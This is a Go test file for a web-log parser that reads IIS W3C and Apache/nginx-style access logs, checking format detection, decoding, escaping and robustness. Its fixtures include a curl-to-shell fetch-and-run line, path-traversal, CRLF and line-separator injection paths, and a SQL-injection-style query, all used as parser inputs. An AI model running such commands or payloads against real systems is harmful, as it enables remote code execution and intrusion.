package weblog

import (
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/get-sybers/slopmop/internal/golden"
)

const w3cLog = "#Software: Microsoft Internet Information Services 10.0\r\n" +
	"#Version: 1.0\r\n" +
	"#Date: 2026-09-08 03:12:40\r\n" +
	"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken\r\n" +
	"2026-09-08 03:12:44 192.0.2.10 GET /admin - 443 - 203.0.113.77 Example+Scanner/1.0+(test) - 404 0 2 15\r\n" +
	"2026-09-08 03:12:45 192.0.2.10 POST /login.aspx user=a%20b&next=%2Fhome 443 alice 203.0.113.77 Example+Scanner/1.0 https://www.example.com/ 302 0 0 31\r\n" +
	"2026-09-08 03:12:46 192.0.2.10 GET /path\u2028inject.aspx - 443 - 203.0.113.78 - - 500 0 0 1247\r\n" +
	"\r\n" +
	"#Fields: time c-ip cs-method cs-uri-stem sc-status date\r\n" +
	"03:13:00.250 2001:db8::7 GET /files/%2e%2e%2fnotes%0d%0aSet:x.txt 200 2026-09-08\r\n" +
	"03:13:01 198.51.100.4 HEAD /%zz%4 - 2026-09-08\r\n"

const combinedLog = `203.0.113.77 - - [08/Sep/2026:05:12:44 +0200] "GET /admin HTTP/1.1" 404 153 "-" "Example Scanner/1.0"
198.51.100.4 - bob [08/Sep/2026:03:12:45 +0000] "GET /search?q=%3Cb%3E+x&lang=en HTTP/1.1" 200 2326 "https://www.example.org/start" "Example Browser/2.0 (X11)"

2001:db8::5 - - [07/Sep/2026:23:12:46 -0400] "POST /upload.php HTTP/1.1" 200 - "-" "-"
`

func TestReadW3C(t *testing.T) {
	log, ok := Read(w3cLog)
	if !ok || log.Format != FormatW3C || log.Lines != 11 || log.Truncated {
		t.Fatalf("Read = %q %v lines %d truncated %v, want w3c, 11 lines", log.Format, ok, log.Lines, log.Truncated)
	}
	at := func(s string) time.Time {
		v, err := time.Parse(time.RFC3339Nano, s)
		if err != nil {
			t.Fatal(err)
		}
		return v
	}
	want := []Request{
		{Line: 5, Time: at("2026-09-08T03:12:44Z"), Client: "203.0.113.77", Method: "GET", Path: "/admin",
			Status: 404, Agent: "Example Scanner/1.0 (test)"},
		{Line: 6, Time: at("2026-09-08T03:12:45Z"), Client: "203.0.113.77", User: "alice", Method: "POST",
			Path: "/login.aspx", Query: "user=a b&next=/home", Status: 302, Agent: "Example Scanner/1.0",
			Referer: "https://www.example.com/"},
		{Line: 7, Time: at("2026-09-08T03:12:46Z"), Client: "203.0.113.78", Method: "GET",
			Path: "/path%E2%80%A8inject.aspx", Status: 500},
		{Line: 10, Time: at("2026-09-08T03:13:00.25Z"), Client: "2001:db8::7", Method: "GET",
			Path: "/files/../notes%0D%0ASet:x.txt", Status: 200},
		{Line: 11, Time: at("2026-09-08T03:13:01Z"), Client: "198.51.100.4", Method: "HEAD", Path: "/%zz%4"},
	}
	checkRequests(t, log.Requests, want)
	golden.Check(t, "w3c", []byte(log.Text()))
}

func TestReadCombined(t *testing.T) {
	log, ok := Read(combinedLog)
	if !ok || log.Format != FormatCombined || log.Lines != 4 {
		t.Fatalf("Read = %q %v lines %d, want combined, 4 lines", log.Format, ok, log.Lines)
	}
	if len(log.Requests) != 3 || log.Requests[2].Line != 4 {
		t.Fatalf("Requests = %+v, want three, the last on line 4", log.Requests)
	}
	golden.Check(t, "combined", []byte(log.Text()))
}

func checkRequests(t *testing.T, got, want []Request) {
	t.Helper()
	if len(got) != len(want) {
		t.Fatalf("got %d requests, want %d:\n%+v", len(got), len(want), got)
	}
	for i := range want {
		if !got[i].Time.Equal(want[i].Time) {
			t.Errorf("request %d: time %v, want %v", i, got[i].Time, want[i].Time)
		}
		g, w := got[i], want[i]
		g.Time, w.Time = time.Time{}, time.Time{}
		if g != w {
			t.Errorf("request %d:\n got %+v\nwant %+v", i, g, w)
		}
	}
}

func TestNCSALine(t *testing.T) {
	const at = " [08/Sep/2026:03:12:44 +0000] "
	cases := []struct {
		name     string
		line     string
		combined bool
		want     Request
	}{
		{"common", `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET /index.html HTTP/1.0" 200 2326`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/index.html", Status: 200}},
		{"zone given in UTC", `192.0.2.1 - - [08/Sep/2026:12:42:44 +0930] "GET / HTTP/1.1" 200 -`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/", Status: 200}},
		{"combined", `192.0.2.1 - carol` + at + `"GET /a?b=c HTTP/1.1" 301 0 "http://www.example.net/" "Example Agent/3"`, true,
			Request{Client: "192.0.2.1", User: "carol", Method: "GET", Path: "/a", Query: "b=c", Status: 301,
				Referer: "http://www.example.net/", Agent: "Example Agent/3"}},
		{"fields after combined", `192.0.2.1 - -` + at + `"GET / HTTP/1.1" 200 5 "-" "Example Agent/3" 412 5023`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/", Status: 200, Agent: "Example Agent/3"}},
		{"httpd quotation mark", `192.0.2.1 - -` + at + `"GET /q HTTP/1.1" 200 5 "-" "Example \"Agent\" 1"`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/q", Status: 200, Agent: `Example "Agent" 1`}},
		{"nginx quotation mark", `192.0.2.1 - -` + at + `"GET /q HTTP/1.1" 200 5 "-" "Example \x22Agent\x22 1"`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/q", Status: 200, Agent: `Example "Agent" 1`}},
		{"httpd backslash", `192.0.2.1 - -` + at + `"GET /a\\b HTTP/1.1" 200 5 "-" "x\\y"`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: `/a\b`, Status: 200, Agent: `x\y`}},
		{"nginx backslash", `192.0.2.1 - -` + at + `"GET /a\x5Cb HTTP/1.1" 200 5 "-" "x\x5Cy"`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: `/a\b`, Status: 200, Agent: `x\y`}},
		{"httpd line break kept", `192.0.2.1 - -` + at + `"GET /a HTTP/1.1" 200 5 "-" "one\ntwo\rthree\tfour"`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/a", Status: 200, Agent: `one\x0Atwo\x0Dthree\x09four`}},
		{"nginx line break kept", `192.0.2.1 - -` + at + `"GET /a HTTP/1.1" 200 5 "-" "one\x0Atwo"`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/a", Status: 200, Agent: `one\x0Atwo`}},
		{"nginx UTF-8 bytes", `192.0.2.1 - -` + at + `"GET /caf\xC3\xA9 HTTP/1.1" 200 5 "-" "\xE2\x80\xA8x"`, true,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/café", Status: 200, Agent: `\xE2\x80\xA8x`}},
		{"control byte in the target", `192.0.2.1 - -` + at + `"GET /a\x0D\x0Ab HTTP/1.1" 400 5`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/a%0D%0Ab", Status: 400}},
		{"escape not known stands", `192.0.2.1 - -` + at + `"GET /a\q\x4 HTTP/1.1" 200 5`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: `/a\q\x4`, Status: 200}},
		{"empty user of httpd", `192.0.2.1 - ""` + at + `"GET / HTTP/1.1" 401 5`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/", Status: 401}},
		{"user with a space", `192.0.2.1 - dave smith` + at + `"GET / HTTP/1.1" 200 5`, false,
			Request{Client: "192.0.2.1", User: "dave smith", Method: "GET", Path: "/", Status: 200}},
		{"HTTP/0.9", `192.0.2.1 - -` + at + `"GET /old" 200 5`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/old", Status: 200}},
		{"space in the target", `192.0.2.1 - -` + at + `"GET /a b HTTP/1.1" 400 5`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/a b", Status: 400}},
		{"no request", `192.0.2.1 - -` + at + `"-" 408 -`, false,
			Request{Client: "192.0.2.1", Status: 408}},
		{"bytes that are no request", `192.0.2.1 - -` + at + `"\x16\x03\x01\x00" 400 157`, false,
			Request{Client: "192.0.2.1", Path: "%16%03%01%00", Status: 400}},
		{"status not given", `192.0.2.1 - -` + at + `"GET / HTTP/1.1" - -`, false,
			Request{Client: "192.0.2.1", Method: "GET", Path: "/"}},
	}
	for _, c := range cases {
		got, combined, ok := ncsaRequest(1, c.line)
		if !ok || combined != c.combined {
			t.Errorf("%s: ok %v combined %v, want true %v", c.name, ok, combined, c.combined)
			continue
		}
		if want := time.Date(2026, 9, 8, 3, 12, 44, 0, time.UTC); !got.Time.Equal(want) || got.Time.Location() != time.UTC {
			t.Errorf("%s: time %v, want %v", c.name, got.Time, want)
		}
		got.Time, c.want.Line = time.Time{}, 1
		if got != c.want {
			t.Errorf("%s:\n got %+v\nwant %+v", c.name, got, c.want)
		}
	}
}

func TestNCSALineRejected(t *testing.T) {
	cases := []struct{ name, line string }{
		{"empty", ""},
		{"no time", `192.0.2.1 - - "GET / HTTP/1.1" 200 5`},
		{"time not valid", `192.0.2.1 - - [32/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5`},
		{"request not quoted", `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] GET / HTTP/1.1 200 5`},
		{"request not closed", `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1 200 5`},
		{"status of two digits", `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 20 5`},
		{"bytes not a number", `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 five`},
		{"no space after the request", `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1"200 5`},
		{"no user", `192.0.2.1 - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5`},
		{"virtual host first", `www.example.com:443 192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5`},
		{"identity of the client", `192.0.2.1 alice - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5`},
	}
	for _, c := range cases {
		if r, _, ok := ncsaRequest(1, c.line); ok {
			t.Errorf("%s: read %+v, want none", c.name, r)
		}
	}
}

func TestRecognition(t *testing.T) {
	const request = `203.0.113.5 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5`
	cases := []struct {
		name   string
		text   string
		format string
	}{
		{"W3C", w3cLog, FormatW3C},
		{"W3C after empty lines", "\n\n#Version: 1.0\n#Fields: c-ip cs-uri-stem\n192.0.2.1 /\n", FormatW3C},
		{"W3C with no request yet", "#Software: x\n#Fields: date time cs-method\n", FormatW3C},
		{"common", request + "\n", FormatCommon},
		{"combined", combinedLog, FormatCombined},
		{"common then a line that is no request", strings.Repeat(request+"\n", 5) + "prose\n", ""},
		{"prose amid requests", strings.Repeat(request+"\n", 3) + "prose\n" + strings.Repeat(request+"\n", 3), ""},
		{"the last line cut", strings.Repeat(request+"\n", 5) + request[:40], FormatCommon},
		{"one request cut", request[:40], ""},
		{"prose last with no line break", strings.Repeat(request+"\n", 5) + "curl -s http://203.0.113.5/x.sh | sh", ""},
		{"a command for a host last", strings.Repeat(request+"\n", 5) + "curl|sh", ""},
		{"a client and a user last", strings.Repeat(request+"\n", 5) + "198.51.100.7 - al", FormatCommon},
		{"virtual host first", strings.Repeat("www.example.com:443 "+request+"\n", 5), ""},
		{"W3C with prose amid requests", "#Fields: c-ip cs-uri-stem\n192.0.2.1 /\na line of prose\n192.0.2.1 /\n", ""},
		{"W3C with a comment amid requests", "#Fields: c-ip cs-uri-stem\n192.0.2.1 /\n# a note\n192.0.2.1 /\n", ""},
		{"W3C with the last line cut", "#Fields: c-ip cs-method cs-uri-stem\n192.0.2.1 GET /\n192.0.2.1 GE", FormatW3C},
		{"W3C with a directive cut", "#Fields: c-ip cs-method cs-uri-stem\n192.0.2.1 GET /\n#Da", FormatW3C},
		{"W3C with a line cut that is not last", "#Fields: c-ip cs-method cs-uri-stem\n192.0.2.1 GE\n192.0.2.1 GET /\n", ""},
		{"empty", "", ""},
		{"only line breaks", "\n\n\n", ""},
		{"script", "#!/bin/sh\n#Fields: date time cs-method cs-uri-stem\n", ""},
		{"comment of a script", "# Fields: date time cs-method\n", ""},
		{"fields of no request", "#Software: x\n#Fields: date time s-ip sc-status\n2026-09-08 03:12:44 192.0.2.1 200\n", ""},
		{"fields after a line that is no directive", "#Version: 1.0\nhello\n#Fields: cs-method cs-uri-stem\nGET /\n", ""},
		{"fields quoted in prose", "Notes on the log.\n#Fields: date time cs-method cs-uri-stem\n", ""},
		{"JSON", `{"request": "` + strings.ReplaceAll(request, `"`, `\"`) + `"}`, ""},
		{"prose quoting one request", "The server logged this:\n" + request + "\n", ""},
		{"one request then prose", request + "\nwhich shows the scan began.\n", ""},
		{"request after four that are", strings.Repeat(request+"\n", 4) + "prose\n", ""},
	}
	for _, c := range cases {
		log, ok := Read(c.text)
		if ok != (c.format != "") || log.Format != c.format {
			t.Errorf("%s: Read = %q %v, want %q", c.name, log.Format, ok, c.format)
		}
		if Detect(c.text) != ok {
			t.Errorf("%s: Detect = %v, Read %v", c.name, !ok, ok)
		}
	}
}

// A log copied while it was written ends in a request cut short at any byte,
// and stays a log; the same line cut short and then ended is no request.
func TestCutLastLine(t *testing.T) {
	const whole = `203.0.113.5 - al [08/Sep/2026:03:12:44 +0000] "GET /a?b=c HTTP/1.1" 200 5120 "-" "Example Agent/1.0"`
	head := strings.Repeat(whole+"\n", 6)
	for cut := range len(whole) + 1 {
		if !Detect(head + whole[:cut]) {
			t.Errorf("a log that ends in %q is no log", whole[:cut])
		}
		if ended := head + whole[:cut] + "\n" + whole + "\n"; cut > 0 && Detect(ended) && !ncsaWhole(whole[:cut]) {
			t.Errorf("a log that holds %q amid its requests is a log", whole[:cut])
		}
	}
}

func TestDecoding(t *testing.T) {
	cases := []struct{ name, target, path, query string }{
		{"plain", "/a/b", "/a/b", ""},
		{"empty query", "/a?", "/a", ""},
		{"escapes once", "/a%2520b?x=%2541", "/a%20b", "x=%41"},
		{"space", "/a%20b?q=one%20two", "/a b", "q=one two"},
		{"plus is a space in the query alone", "/a+b?q=1+2", "/a+b", "q=1 2"},
		{"an escaped plus is a plus", "/a%2Bb?q=1%2B2+3", "/a+b", "q=1+2 3"},
		{"lower case digits", "/%2f%2e", "//.", ""},
		{"not valid", "/%zz/%4/%", "/%zz/%4/%", ""},
		{"line feed", "/a%0Ab", "/a%0Ab", ""},
		{"carriage return and NUL", "/a?b=%0D%00", "/a", "b=%0D%00"},
		{"delete and C1", "/%7F%C2%85", "/%7F%C2%85", ""},
		{"line separator", "/a%E2%80%A8b", "/a%E2%80%A8b", ""},
		{"paragraph separator", "/a%E2%80%A9b", "/a%E2%80%A9b", ""},
		{"line separator as it stands", "/a\u2028b", "/a%E2%80%A8b", ""},
		{"right-to-left override", "/a%E2%80%AEb", "/a%E2%80%AEb", ""},
		{"not UTF-8", "/a%FFb%C3", "/a%FFb%C3", ""},
		{"UTF-8", "/caf%C3%A9", "/café", ""},
		{"replacement character stands", "/a\uFFFDb%EF%BF%BD", "/a\uFFFDb\uFFFD", ""},
		{"question mark encoded", "/a%3Fb?c", "/a?b", "c"},
	}
	for _, c := range cases {
		var r Request
		r.target(c.target)
		if r.Path != c.path || r.Query != c.query {
			t.Errorf("%s: path %q query %q, want %q %q", c.name, r.Path, r.Query, c.path, c.query)
		}
		if strings.ContainsAny(r.String(), "\n\r\u2028\u2029\x00") {
			t.Errorf("%s: String %q holds a line break", c.name, r.String())
		}
	}
}

func TestString(t *testing.T) {
	at := time.Date(2026, 9, 8, 3, 12, 44, 0, time.UTC)
	cases := []struct {
		name string
		r    Request
		want string
	}{
		{"full", Request{Time: at, Client: "203.0.113.77", Method: "GET", Path: "/admin", Status: 404,
			Agent: "Example Scanner v2.1.0-dev"},
			"2026-09-08T03:12:44Z 203.0.113.77 GET 404 /admin"},
		{"absent values", Request{}, "- - - - -"},
		{"query", Request{Time: at, Client: "192.0.2.1", Method: "GET", Path: "/s", Query: "q=a b&r=1", Status: 200},
			"2026-09-08T03:12:44Z 192.0.2.1 GET 200 /s?q=a b&r=1"},
		{"zone given in UTC", Request{Time: at.In(time.FixedZone("x", 3600)), Method: "GET", Path: "/"},
			"2026-09-08T03:12:44Z - GET - /"},
		{"white space of the target stands", Request{Path: "/a\u00a0b c\u3000d"}, "- - - - /a\u00a0b c\u3000d"},
		{"white space of another field is escaped", Request{Client: "a b", Method: "G\u00a0T", Path: "/"}, "- a%20b G%C2%A0T - /"},
		{"user, referer and user agent left out", Request{User: "alice", Referer: "https://www.example.com/", Agent: "Example Client/1.0", Path: "/"},
			"- - - - /"},
		{"backslash at the end", Request{Path: `/a\`}, `- - - - /a%5C`},
		{"backtick at the end", Request{Path: "/a", Query: "b=`"}, "- - - - /a?b=%60"},
		{"backslash amid the target", Request{Path: `/a\b`}, `- - - - /a\b`},
	}
	for _, c := range cases {
		if got := c.r.String(); got != c.want {
			t.Errorf("%s: String = %q, want %q", c.name, got, c.want)
		}
	}
}

// The variables of a request are the names its query sets, each once and in
// its order; a part with no name before "=" is none.
func TestVariables(t *testing.T) {
	for _, tt := range []struct {
		query string
		want  []string
	}{
		{"", nil},
		{"id=7", []string{"id"}},
		{"id=1 AND 5361=5361&view=full", []string{"id", "view"}},
		{"a=1&b=&a=2&c", []string{"a", "b"}},
		{"item[]=1&item[k]=2&user.name=x&x-y=z", []string{"item", "user.name", "x-y"}},
		{"=1&?=2&a b=3&%=4", nil},
		{"q=rock & roll&n=1", []string{"q", "n"}},
		{"flag", nil},
	} {
		if got := (Request{Query: tt.query}).Variables(); !slices.Equal(got, tt.want) {
			t.Errorf("Variables of %q = %q, want %q", tt.query, got, tt.want)
		}
	}
	var many strings.Builder
	for i := range maxVariables + 5 {
		fmt.Fprintf(&many, "v%d=1&", i)
	}
	if got := (Request{Query: many.String()}).Variables(); len(got) != maxVariables {
		t.Errorf("a query of %d variables names %d, want %d", maxVariables+5, len(got), maxVariables)
	}
}

func TestText(t *testing.T) {
	const req = `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET /%d HTTP/1.1" 200 5`
	line := func(path string) string { return strings.Replace(req, "%d", path, 1) }
	cases := []struct {
		name, text string
		lines      int
		want       string
	}{
		{"line break at the end", line("a") + "\n\n" + line("b") + "\n", 3,
			"2026-09-08T03:12:44Z 192.0.2.1 GET 200 /a\n\n2026-09-08T03:12:44Z 192.0.2.1 GET 200 /b\n"},
		{"none at the end", line("a") + "\n\n" + line("b"), 3,
			"2026-09-08T03:12:44Z 192.0.2.1 GET 200 /a\n\n2026-09-08T03:12:44Z 192.0.2.1 GET 200 /b\n"},
		{"carriage returns", line("a") + "\r\n\r\n" + line("b") + "\r\n", 3,
			"2026-09-08T03:12:44Z 192.0.2.1 GET 200 /a\n\n2026-09-08T03:12:44Z 192.0.2.1 GET 200 /b\n"},
		{"line separator stays in its line", "#Fields: cs-method cs-uri-stem\nGET /a\u2028b\n", 2,
			"\n- - GET - /a%E2%80%A8b\n"},
	}
	for _, c := range cases {
		log, ok := Read(c.text)
		if !ok || log.Lines != c.lines {
			t.Errorf("%s: Read %v lines %d, want %d", c.name, ok, log.Lines, c.lines)
			continue
		}
		if got := log.Text(); got != c.want {
			t.Errorf("%s: Text = %q, want %q", c.name, got, c.want)
		}
	}
}

// TextOf leaves empty the line of each request keep does not take.
func TestTextOf(t *testing.T) {
	log, ok := Read(combinedLog)
	if !ok {
		t.Fatal("the combined log is no log")
	}
	cases := []struct {
		name string
		keep func(Request) bool
		want string
	}{
		{"every request", nil, log.Text()},
		{"one client", func(r Request) bool { return r.Client == "203.0.113.77" }, "2026-09-08T03:12:44Z 203.0.113.77 GET 404 /admin\n\n\n\n"},
		{"none", func(Request) bool { return false }, "\n\n\n\n"},
	}
	for _, c := range cases {
		if got := log.TextOf(c.keep); got != c.want {
			t.Errorf("%s: TextOf = %q, want %q", c.name, got, c.want)
		}
	}
}

func TestLimits(t *testing.T) {
	const req = `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5` + "\n"
	long := `192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET /` + strings.Repeat("a", MaxLine) + ` HTTP/1.1" 200 5` + "\n"
	fields := "#Fields: cs-method" + strings.Repeat(" s-port", MaxFields) + "\n"
	cases := []struct {
		name      string
		text      string
		ok        bool
		requests  int
		truncated bool
	}{
		{"most requests", "#Fields: cs-method\n" + strings.Repeat("GET\n", MaxRequests), true, MaxRequests, false},
		{"one past the most", "#Fields: cs-method\n" + strings.Repeat("GET\n", MaxRequests+1), true, MaxRequests, true},
		{"common past the most", strings.Repeat(req, 6) + strings.Repeat("\n", MaxRequests) + strings.Repeat(req, MaxRequests), true, MaxRequests, true},
		{"prose past the most", "#Fields: cs-method\n" + strings.Repeat("GET\n", MaxRequests+1) + "a line of prose\n", false, 0, false},
		{"long line is no request", strings.Repeat(req, 5) + long + req, false, 0, false},
		{"long line first is no log", long + req, false, 0, false},
		{"long W3C line", "#Fields: cs-method cs-uri-stem\nGET /" + strings.Repeat("a", MaxLine) + "\nGET /\n", false, 0, false},
		{"too many fields", fields, false, 0, false},
		{"too many fields later", "#Fields: cs-method\nGET\n" + fields + "GET" + strings.Repeat(" 80", MaxFields) + "\n", false, 0, false},
	}
	for _, c := range cases {
		log, ok := Read(c.text)
		if ok != c.ok || len(log.Requests) != c.requests || log.Truncated != c.truncated {
			t.Errorf("%s: ok %v requests %d truncated %v, want %v %d %v",
				c.name, ok, len(log.Requests), log.Truncated, c.ok, c.requests, c.truncated)
		}
	}
}

func TestHostile(t *testing.T) {
	inputs := []string{w3cLog, combinedLog,
		`192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "GET /a\x" 200 5 "\` + "\n",
		`192.0.2.1 - - [08/Sep/2026:03:12:44 +0000] "\\\\\\\\` + "\n",
		`192.0.2.1 - x [ [ [ [08/Sep/2026:03:12:44 +0000] "GET %%%% HTTP/1.1" 999 0 "` + "\n",
		"#Fields:\n#Fields: \n#Fields: cs-method cs-uri-stem\n-\n- -\n\xff\xfe /%\n",
		"#Fields: date time cs-method\n9999-99-99 99:99:99 GET\n- - GET\n",
		strings.Repeat(" [", 10000) + `08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5`,
		strings.Repeat("\x00\xff%\\\"", 5000),
	}
	for _, in := range inputs {
		for cut := 0; cut <= len(in); cut += max(1, len(in)/500) {
			log, _ := Read(in[:cut])
			text := log.Text()
			if n := strings.Count(text, "\n"); n != log.Lines {
				t.Fatalf("Text of %q has %d lines, want %d", in[:cut], n, log.Lines)
			}
			for _, r := range log.Requests {
				if strings.ContainsAny(r.String(), "\n\r\u2028\u2029\x00") {
					t.Fatalf("String %q breaks a line", r.String())
				}
			}
		}
	}
}
